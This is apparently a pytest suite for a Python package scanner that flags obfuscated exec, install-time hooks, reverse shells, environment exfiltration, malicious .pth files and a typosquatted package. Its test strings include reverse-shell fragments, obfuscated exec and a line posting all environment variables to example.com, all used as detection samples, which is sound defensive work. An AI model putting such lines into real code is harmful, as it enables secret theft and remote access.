from pkgsentry.analyzers.python_ast import scan_pth, scan_python
from pkgsentry.findings import Severity
from pkgsentry.scanner import scan_path

from conftest import BENIGN_MODULE, BENIGN_SETUP, MALICIOUS_SETUP, make_targz


def rule_ids(findings):
    return {f.rule_id for f in findings}


def test_obfuscated_exec_is_critical_even_with_alias():
    src = "import base64 as b\nexec(b.b64decode('cHJpbnQoMSk='))\n"
    findings, err = scan_python("mod.py", src)
    assert err is None
    assert any(f.rule_id == "PY-OBFUSCATED-EXEC" and f.severity == Severity.CRITICAL for f in findings)


def test_obfuscated_exec_via_from_import_and_zlib():
    src = "from zlib import decompress\nfrom base64 import b64decode as d\nexec(decompress(d('eJw=')))\n"
    findings, _ = scan_python("mod.py", src)
    assert "PY-OBFUSCATED-EXEC" in rule_ids(findings)


def test_obfuscated_exec_via_dunder_import():
    src = "exec(__import__('base64').b64decode('cHJpbnQoMSk='))\n"
    findings, _ = scan_python("mod.py", src)
    assert "PY-OBFUSCATED-EXEC" in rule_ids(findings)


def test_literal_exec_is_not_flagged():
    findings, _ = scan_python("mod.py", "exec('x = 1')\n")
    assert findings == []


def test_install_time_hooks_and_network():
    findings, _ = scan_python("setup.py", MALICIOUS_SETUP, install_time=True)
    ids = rule_ids(findings)
    assert {"PY-INSTALL-HOOK", "PY-OBFUSCATED-EXEC", "PY-INSTALL-NETWORK", "PY-ENV-DUMP"} <= ids


def test_subprocess_in_setup_is_high_but_low_noise_elsewhere():
    src = "import subprocess\nsubprocess.run(['echo', 'hi'])\n"
    at_install, _ = scan_python("setup.py", src, install_time=True)
    normal, _ = scan_python("lib.py", src, install_time=False)
    assert any(f.rule_id == "PY-INSTALL-PROCESS" and f.severity == Severity.HIGH for f in at_install)
    assert normal == []


def test_reverse_shell_patterns():
    dup2 = "import socket, os\ns = socket.socket()\nos.dup2(s.fileno(), 0)\n"
    pty = "import socket, pty\ns = socket.socket()\npty.spawn('/bin/sh')\n"
    assert "PY-REVERSE-SHELL" in rule_ids(scan_python("a.py", dup2)[0])
    assert "PY-REVERSE-SHELL" in rule_ids(scan_python("b.py", pty)[0])


def test_pty_spawn_alone_is_not_a_reverse_shell():
    findings, _ = scan_python("demo.py", "import pty\npty.spawn(['bash'])\n")
    assert "PY-REVERSE-SHELL" not in rule_ids(findings)


def test_env_copy_alone_is_low_but_env_plus_network_is_high():
    alone, _ = scan_python("lib.py", BENIGN_MODULE)
    assert all(f.severity <= Severity.LOW for f in alone)
    exfil = "import os, requests\nrequests.post('https://example.com', json=dict(os.environ))\n"
    findings, _ = scan_python("lib.py", exfil)
    assert any(f.rule_id == "PY-ENV-EXFIL" and f.severity == Severity.HIGH for f in findings)


def test_syntax_error_is_reported_not_raised():
    findings, err = scan_python("broken.py", "def (:\n")
    assert findings == [] and "could not parse" in err


def test_pth_file_rules():
    benign = "import _virtualenv\n"
    evil = "import os, base64; exec(base64.b64decode('cHJpbnQoMSk='))\n"
    assert rule_ids(scan_pth("x.pth", benign)) == {"PY-PTH-IMPORT"}
    assert rule_ids(scan_pth("x.pth", evil)) == {"PY-PTH-EXEC"}
    assert scan_pth("x.pth", "/some/path/only\n") == []


def test_full_malicious_sdist_is_flagged(tmp_path):
    archive = make_targz(tmp_path / "reqeusts-0.0.1.tar.gz", {
        "reqeusts-0.0.1/setup.py": MALICIOUS_SETUP,
        "reqeusts-0.0.1/PKG-INFO": "Metadata-Version: 2.1\nName: reqeusts\nVersion: 0.0.1\n",
    })
    result = scan_path(archive)
    assert result.ecosystem == "pypi"
    assert result.package_name == "reqeusts"
    assert result.verdict == "likely-malicious"
    assert "TYPOSQUAT" in rule_ids(result.findings)
    assert "RAW-IP-URL" in rule_ids(result.findings)


def test_benign_sdist_is_clean(tmp_path):
    archive = make_targz(tmp_path / "tidy-utils-1.0.0.tar.gz", {
        "tidy-utils-1.0.0/setup.py": BENIGN_SETUP,
        "tidy-utils-1.0.0/PKG-INFO": "Metadata-Version: 2.1\nName: tidy-utils\nVersion: 1.0.0\n",
        "tidy-utils-1.0.0/tidy_utils/__init__.py": BENIGN_MODULE,
    })
    result = scan_path(archive)
    assert result.verdict == "no-strong-indicators"
    assert result.score == 0
